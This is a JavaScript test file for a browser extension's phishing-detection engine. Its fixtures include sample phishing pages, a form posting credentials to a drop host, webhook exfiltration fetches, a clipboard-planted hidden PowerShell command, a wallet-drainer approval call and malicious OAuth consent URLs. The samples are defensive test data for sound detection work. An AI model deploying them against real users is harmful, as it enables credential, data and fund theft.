import test from "node:test";
import assert from "node:assert/strict";
import { createRequire } from "node:module";

const require = createRequire(import.meta.url);
const liteBrands = require("../chrome_extension/bg/lite_brands.js");
const urlAnalyzer = require("../chrome_extension/bg/lite_url_analyzer.js");
const contentAnalyzer = require("../chrome_extension/bg/lite_content_analyzer.js");
const { createLiteEngine } = require("../chrome_extension/bg/lite_engine.js");

const engine = createLiteEngine({
  brandsConfig: liteBrands,
  urlAnalyzer,
  contentAnalyzer,
});

function findingIds(report) {
  return new Set((report.findings || []).map((f) => f.id));
}

test("normalizeUrl adds https:// to bare domains and preserves dangerous schemes", () => {
  assert.equal(urlAnalyzer.normalizeUrl("example.com/login"), "https://example.com/login");
  assert.equal(urlAnalyzer.normalizeUrl("  http://example.com  "), "http://example.com");
  assert.equal(urlAnalyzer.normalizeUrl("javascript:alert(1)"), "javascript:alert(1)");
  assert.equal(urlAnalyzer.normalizeUrl("data:text/html,<h1>hi</h1>"), "data:text/html,<h1>hi</h1>");
  assert.equal(urlAnalyzer.normalizeUrl("vbscript:msgbox(1)"), "vbscript:msgbox(1)");
});

test("dangerous schemes trigger CRITICAL hard_block", () => {
  const report = engine.scan({ url: "javascript:fetch('https://evil.xyz')" });
  assert.equal(report.engine_mode, "lite");
  assert.match(report.scan_id, /^lite_[0-9a-f]{12}$/);
  assert.equal(report.verdict, "CRITICAL");
  assert.equal(report.recommended_action, "hard_block");
  assert.ok(findingIds(report).has("URL_DANGEROUS_SCHEME"));
});

test("obfuscated IPs (hex, decimal, octal) are detected BEFORE new URL() normalization", () => {
  for (const url of ["http://0x7f.1/", "http://2130706433/", "http://0177.0.0.1/"]) {
    const report = engine.scan({ url });
    assert.ok(
      findingIds(report).has("URL_OBFUSCATED_IP_HOST"),
      `Expected URL_OBFUSCATED_IP_HOST for ${url}, got ${[...findingIds(report)].join(",")}`
    );
    assert.ok(report.risk_score >= 50);
  }
});

test("userinfo@ spoofing is detected on raw authority", () => {
  const report = engine.scan({ url: "https://paypal.com@evil-login.xyz/auth" });
  const ids = findingIds(report);
  assert.ok(ids.has("URL_USERINFO_SPOOF"));
  assert.equal(report.recommended_action, "hard_block");
});

test("Punycode homograph attack (xn--80ak6aa92e.com) is detected", () => {
  const report = engine.scan({ url: "https://xn--80ak6aa92e.com/" });
  const ids = findingIds(report);
  assert.ok(ids.has("URL_PUNYCODE_HOMOGRAPH"), `Got findings: ${[...ids].join(",")}`);
  assert.ok(report.risk_score >= 50);
});

test("brand typosquatting and combosquatting are detected", () => {
  const typo = engine.scan({ url: "https://paypa1-verify.xyz/login" });
  assert.ok(findingIds(typo).has("URL_BRAND_TYPOSQUATTING"));
  assert.ok(findingIds(typo).has("URL_HIGH_RISK_TLD"));
  assert.equal(typo.recommended_action, "hard_block");

  const combo = engine.scan({ url: "https://sber-security.xyz/auth" });
  assert.ok(findingIds(combo).has("URL_BRAND_COMBOSQUATTING"));
  assert.ok(combo.risk_score >= 45);
});

test("revoked financial institution domains are distrusted and flagged", () => {
  const customEngine = createLiteEngine({
    brandsConfig: {
      ...liteBrands,
      revoked_domains: { "closedbank.example": { reason: "license_revoked" } },
      exact_trusted_hosts: [...liteBrands.exact_trusted_hosts, "closedbank.example"],
    },
    urlAnalyzer,
    contentAnalyzer,
  });
  const report = customEngine.scan({ url: "https://closedbank.example/login" });
  assert.equal(report.network.is_trusted_domain, false);
  assert.ok(findingIds(report).has("URL_REVOKED_FINANCIAL_INSTITUTION"));
});

test("zero false positives on trusted domains and local/private hosts (even with password form)", () => {
  for (const url of ["https://google.com", "https://github.com", "https://sberbank.ru"]) {
    const report = engine.scan({ url });
    assert.equal(report.verdict, "SAFE", `Expected SAFE for ${url}`);
    assert.equal(report.recommended_action, "allow");
    assert.equal(report.network.is_trusted_domain, true);
    assert.equal(report.findings.length, 0);
    // No false 'warn' in checks for Lite mode
    const warnChecks = report.checks.filter((c) => c.status === "warn" || c.status === "fail");
    assert.equal(warnChecks.length, 0, `Unexpected warn/fail checks on ${url}`);
    const domCheck = report.checks.find((c) => c.id === "dom_content");
    assert.equal(domCheck.status, "skipped");
  }

  const loginHtml = '<html><body><form action="/login"><input type="password" name="p"></form></body></html>';
  for (const localUrl of ["http://localhost:3000/login", "http://192.168.1.1/admin"]) {
    const report = engine.scan({ url: localUrl, renderedHtml: loginHtml });
    assert.equal(report.verdict, "SAFE", `Expected SAFE for local host ${localUrl}`);
    assert.equal(report.recommended_action, "allow");
    assert.equal(report.findings.length, 0);
  }
});

test("unknown non-trusted domain on URL-only scan returns UNVERIFIED with dom_content skipped", () => {
  const report = engine.scan({ url: "https://some-random-blog-example.org/post/1" });
  assert.equal(report.verdict, "UNVERIFIED");
  assert.equal(report.recommended_action, "allow");
  const domCheck = report.checks.find((c) => c.id === "dom_content");
  assert.equal(domCheck.status, "skipped");
});

test("DOM password + cross-origin action + brand spoofing triggers compound CRITICAL hard_block", () => {
  const html = `
    <html>
      <head><title>PayPal Sign In</title></head>
      <body>
        <form action="https://collector-drop.ru/steal.php" method="POST">
          <input type="email" name="u" />
          <input type="password" name="p" />
        </form>
      </body>
    </html>
  `;
  const report = engine.scan({ url: "https://paypa1-verify.xyz/login", renderedHtml: html });
  const ids = findingIds(report);
  assert.ok(ids.has("URL_BRAND_TYPOSQUATTING"));
  assert.ok(ids.has("DOM_PASSWORD_ON_UNTRUSTED"));
  assert.ok(ids.has("DOM_CROSS_ORIGIN_PASSWORD"));
  assert.ok(ids.has("DOM_TITLE_BRAND_MISMATCH"));
  assert.ok(ids.has("COMPOUND_CREDENTIAL_PHISHING"));
  assert.equal(report.verdict, "CRITICAL");
  assert.equal(report.recommended_action, "hard_block");
  assert.equal(report.dom_stats.forms_count, 1);
  assert.equal(report.dom_stats.password_inputs, 1);
});

test("DOM seed phrase harvesting is detected as CRITICAL", () => {
  const inputs = Array.from({ length: 12 }, (_, i) => `<input name="word_${i + 1}" placeholder="Seed word ${i + 1}">`).join("");
  const html = `<html><body><h1>Enter Secret Recovery Phrase</h1><form>${inputs}</form></body></html>`;
  const report = engine.scan({ url: "https://wallet-restore-example.org/", renderedHtml: html });
  assert.ok(findingIds(report).has("DOM_SEED_PHRASE_HARVEST"));
  assert.equal(report.dom_stats.seed_phrase_inputs, 12);
  assert.ok(report.risk_score >= 75);
});

test("Telegram and Discord webhook exfiltration are detected as CRITICAL", () => {
  const tgHtml = `<html><script>fetch("https://api.telegram.org/bot123456789:AAFakeTokenValue1234567890abcd/sendMessage")</script></html>`;
  const tgReport = engine.scan({ url: "https://unknown-site.org/", renderedHtml: tgHtml });
  assert.ok(findingIds(tgReport).has("DOM_EXFIL_TELEGRAM"));

  const dcHtml = `<html><script>fetch("https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz123456")</script></html>`;
  const dcReport = engine.scan({ url: "https://unknown-site.org/", renderedHtml: dcHtml });
  assert.ok(findingIds(dcReport).has("DOM_EXFIL_WEBHOOK"));
});

test("ClickFix / Pastejacking and BitB fake window are detected", () => {
  const clickfixHtml = `
    <html><body>
      <p>Verify you are human: Press Win + R then Ctrl + V</p>
      <script>
        navigator.clipboard.writeText("powershell -w hidden -enc SQBFAFgA");
      </script>
    </body></html>
  `;
  const cfReport = engine.scan({ url: "https://captcha-check-example.org/", renderedHtml: clickfixHtml });
  assert.ok(findingIds(cfReport).has("JS_CLICKFIX_PASTEJACKING"));
  assert.equal(cfReport.recommended_action, "hard_block");

  const bitbHtml = `
    <html><body>
      <div class="fake-window">
        <div class="title-bar">Sign in - Google Accounts</div>
        <div class="address-bar">https://accounts.google.com/signin/v2/identifier</div>
      </div>
    </body></html>
  `;
  const bitbReport = engine.scan({ url: "https://promo-offer-example.org/", renderedHtml: bitbHtml });
  assert.ok(findingIds(bitbReport).has("DOM_BITB_FAKE_WINDOW"));
});

test("Web3 drainer signatures are detected even on UGC hosts (github.io)", () => {
  const html = `
    <html><script>
      ethereum.request({ method: "eth_signTypedData_v4", params: [addr, JSON.stringify({ primaryType: "Permit2" })] });
      contract.setApprovalForAll(attacker, true);
    </script></html>
  `;
  const report = engine.scan({ url: "https://airdrop-claim.github.io/", renderedHtml: html });
  const ids = findingIds(report);
  assert.ok(ids.has("WEB3_DRAINER_APPROVAL"));
  assert.ok(ids.has("WEB3_PERMIT_BLIND_SIGN"));
  assert.ok(ids.has("COMPOUND_WEB3_DRAINER"));
  assert.equal(report.verdict, "CRITICAL");
  assert.equal(report.recommended_action, "hard_block");
});

test("hidden cross-origin iframe is detected", () => {
  const html = `<html><body><iframe src="https://tracker-evil.net/payload" style="display:none;width:0;height:0"></iframe></body></html>`;
  const report = engine.scan({ url: "https://news-example.org/", renderedHtml: html });
  assert.ok(findingIds(report).has("DOM_HIDDEN_IFRAME"));
  assert.equal(report.dom_stats.hidden_iframes, 1);
});

test("performance: 1.5 MB HTML is scanned in under 50 ms without ReDoS", () => {
  const chunk = '<div class="item"><span>Lorem ipsum dolor sit amet, consectetur adipiscing elit.</span></div>\n';
  const bigHtml = "<html><body>" + chunk.repeat(18000) + "</body></html>";
  assert.ok(bigHtml.length >= 1_500_000, `Expected >= 1.5MB, got ${bigHtml.length}`);

  const t0 = performance.now();
  const report = engine.scan({ url: "https://large-page-example.org/", renderedHtml: bigHtml });
  const elapsed = performance.now() - t0;

  assert.equal(report.engine_mode, "lite");
  assert.ok(elapsed < 50, `Expected < 50 ms on 1.5 MB HTML, took ${elapsed.toFixed(2)} ms`);
});

test("OAuth Illicit Consent Grant: MS GUID scope, Google continue=, Chained Open Redirect, and PII masking", () => {
  assert.ok(engine.LITE_HIGH_CONFIDENCE_IDS.has("URL_OAUTH_ILLICIT_CONSENT"));
  assert.ok(engine.LITE_HIGH_CONFIDENCE_IDS.has("DOM_DEVICE_CODE_PHISHING_LURE"));

  // 1) MS Graph GUID scope + workers.dev redirect_uri + login_hint PII masking
  const msUrl =
    "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=11111111-2222-3333-4444-555555555555" +
    "&response_type=code" +
    "&redirect_uri=https%3A%2F%2Fevil-collector.workers.dev%2Fcallback" +
    "&scope=openid+00000003-0000-0000-c000-000000000000%2FMail%2EReadWrite" +
    "&login_hint=victim.user%40corp-example.com&state=sec_state_1&nonce=sec_nonce_2";

  const msRep = engine.scan({ url: msUrl });
  assert.equal(msRep.verdict, "CRITICAL");
  assert.equal(msRep.risk_score, 80);
  assert.equal(msRep.recommended_action, "hard_block");
  assert.equal(msRep.network.is_trusted_domain, false);
  assert.ok(findingIds(msRep).has("URL_OAUTH_ILLICIT_CONSENT"));
  assert.equal(findingIds(msRep).has("URL_OPEN_REDIRECT_PARAM"), false);
  const oauthFinding = msRep.findings.find((f) => f.id === "URL_OAUTH_ILLICIT_CONSENT");
  assert.equal(oauthFinding.evidence.includes("victim.user"), false);
  assert.equal(oauthFinding.evidence.includes("sec_state_1"), false);
  assert.ok(oauthFinding.evidence.includes("[REDACTED]"));

  // 2) Google 302 -> /v3/signin/identifier?continue=<encoded_authorize>
  const innerGoogle =
    "https://accounts.google.com/o/oauth2/v2/auth" +
    "?client_id=123.apps.googleusercontent.com&response_type=code" +
    "&scope=https%3A%2F%2Fmail.google.com%2F" +
    "&redirect_uri=https%3A%2F%2Fsteal.trycloudflare.com%2Fcb";
  const googleContinue =
    "https://accounts.google.com/v3/signin/identifier?continue=" + encodeURIComponent(innerGoogle);
  const gRep = engine.scan({ url: googleContinue });
  assert.equal(gRep.verdict, "CRITICAL");
  assert.equal(gRep.recommended_action, "hard_block");
  assert.ok(findingIds(gRep).has("URL_OAUTH_ILLICIT_CONSENT"));

  // 3) Chained Open Redirect inside trusted redirect_uri -> forced Tier A CRITICAL
  const chainedRedir = "https://www.google.com/url?q=https%3A%2F%2Fevil-drop.xyz%2Fcollect";
  const chainedOauth =
    "https://accounts.google.com/o/oauth2/v2/auth" +
    "?client_id=123.apps.googleusercontent.com&response_type=code" +
    "&scope=https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fdrive" +
    "&redirect_uri=" + encodeURIComponent(chainedRedir);
  const chRep = engine.scan({ url: chainedOauth });
  assert.equal(chRep.verdict, "CRITICAL");
  assert.equal(chRep.recommended_action, "hard_block");
  assert.ok(findingIds(chRep).has("URL_OAUTH_ILLICIT_CONSENT"));
});

test("OAuth Lite calibration: soft_warn vs runtime_guard and 0 FP on OIDC & reputable SaaS (Notion, Calendly, Zoom)", () => {
  // Critical mail scope on unverified HTTPS -> +55 DANGEROUS (soft_warn)
  const critMailUnverified = engine.scan({
    url:
      "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
      "?client_id=abc&response_type=code&scope=Mail.ReadWrite" +
      "&redirect_uri=https%3A%2F%2Funknown-crm-tool.io%2Foauth%2Fcallback",
  });
  assert.equal(critMailUnverified.risk_score, 55);
  assert.equal(critMailUnverified.verdict, "DANGEROUS");
  assert.equal(critMailUnverified.recommended_action, "soft_warn");

  // Non-mail scope (drive.file / repo) on unverified HTTPS without Tranco -> +38 SUSPICIOUS (runtime_guard)
  const modScopeUnverified = engine.scan({
    url:
      "https://github.com/login/oauth/authorize" +
      "?client_id=Iv1.123&scope=repo&redirect_uri=https%3A%2F%2Fcustom-ci-app.io%2Fcb",
  });
  assert.equal(modScopeUnverified.risk_score, 38);
  assert.equal(modScopeUnverified.verdict, "SUSPICIOUS");
  assert.equal(modScopeUnverified.recommended_action, "runtime_guard");

  // OAuth Callback Trampoline (OIDC + Tier A) -> +28 SUSPICIOUS (runtime_guard)
  const trampoline = engine.scan({
    url:
      "https://accounts.google.com/o/oauth2/v2/auth" +
      "?client_id=123&response_type=code&scope=openid+email+profile" +
      "&redirect_uri=https%3A%2F%2Ftrampoline-login.vercel.app%2Fapi%2Fcb",
  });
  assert.equal(trampoline.risk_score, 28);
  assert.equal(trampoline.verdict, "SUSPICIOUS");
  assert.equal(trampoline.recommended_action, "runtime_guard");

  // Benign standard OIDC + Reputable SaaS (Calendly / Notion / Zoom) -> SAFE (0/100)
  const safeOauthUrls = [
    "https://accounts.google.com/o/oauth2/v2/auth?client_id=123&response_type=code&scope=openid+email+profile&redirect_uri=https%3A%2F%2Fordinary-saas.org%2Fauth%2Fcb",
    "https://accounts.google.com/o/oauth2/v2/auth?client_id=456&response_type=code&scope=https%3A%2F%2Fwww.googleapis.com%2Fauth%2Fgmail.send&redirect_uri=https%3A%2F%2Fcalendly.com%2Fgoogle%2Fcb",
    "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=789&response_type=code&scope=Files.ReadWrite.All&redirect_uri=https%3A%2F%2Fwww.notion.so%2FmicrosoftCallback",
    "https://oauth.yandex.ru/authorize?response_type=code&client_id=999&redirect_uri=https%3A%2F%2Fzoom.us%2Foauth%2Fcb",
  ];
  for (const url of safeOauthUrls) {
    const rep = engine.scan({ url });
    assert.equal(rep.verdict, "SAFE", `Expected SAFE for ${url}`);
    assert.equal(rep.risk_score, 0);
    assert.equal(rep.recommended_action, "allow");
    assert.equal(rep.findings.length, 0);
  }
});

test("Device Code Phishing in Lite Engine: sites.google.com lure, UPPERCASE check, and anti-Text-Stuffing", () => {
  // 1) Active lure on sites.google.com UGC -> CRITICAL hard_block
  const ugcLureHtml = `
    <html><body>
      <h2>Corporate Document Portal</h2>
      <p>Copy code <b>B7K9M2X4P</b> and enter code on Microsoft portal:</p>
      <a href="https://microsoft.com/devicelogin">Continue to Microsoft</a>
    </body></html>
  `;
  const lureRep = engine.scan({
    url: "https://sites.google.com/view/q4-board-deck",
    renderedHtml: ugcLureHtml,
  });
  assert.ok(findingIds(lureRep).has("DOM_DEVICE_CODE_PHISHING_LURE"));
  assert.equal(lureRep.verdict, "CRITICAL");
  assert.equal(lureRep.recommended_action, "hard_block");

  // 2) Lowercase office365 / windows11 -> 0 FP
  const lowercaseHtml = `
    <html><body>
      <p>On windows11 with office365, never enter code from emails on microsoft.com/devicelogin.</p>
    </body></html>
  `;
  const lowRep = engine.scan({
    url: "https://helpdesk-portal-example.org/guide",
    renderedHtml: lowercaseHtml,
  });
  assert.equal(findingIds(lowRep).has("DOM_DEVICE_CODE_PHISHING_LURE"), false);
  assert.equal(lowRep.verdict, "SAFE");

  // 3) Text stuffing (3000+ chars of RFC 8628 + interactive link to /devicelogin) -> STILL CRITICAL!
  const rfcText =
    "Analysis of Storm-2372 abusing RFC 8628 Device Authorization Grant in enterprise tenants. ".repeat(36);
  const stuffedHtml = `
    <html><body>
      <p>Please enter verification code F9K3M7Q2X to sign in:</p>
      <a href="https://microsoft.com/devicelogin">Verify Account</a>
      <div>${rfcText}</div>
    </body></html>
  `;
  const stuffedRep = engine.scan({
    url: "https://teams-auth-portal.org/verify",
    renderedHtml: stuffedHtml,
  });
  assert.ok(findingIds(stuffedRep).has("DOM_DEVICE_CODE_PHISHING_LURE"));
  assert.equal(stuffedRep.verdict, "CRITICAL");

  // 4) Genuine static educational article (> 2500 chars, NO interactive link/button/clipboard) -> SAFE
  const staticArticleHtml = `
    <html><body>
      <article>
        <h1>Threat Report: Storm-2372 Device Code Phishing</h1>
        <p>${rfcText}</p>
        <p>Attackers display an example string such as enter code F9K3M7Q2X on microsoft.com/devicelogin.</p>
      </article>
    </body></html>
  `;
  const articleRep = engine.scan({
    url: "https://cyber-defense-blog.org/storm-2372",
    renderedHtml: staticArticleHtml,
  });
  assert.equal(findingIds(articleRep).has("DOM_DEVICE_CODE_PHISHING_LURE"), false);
  assert.equal(articleRep.verdict, "SAFE");
});
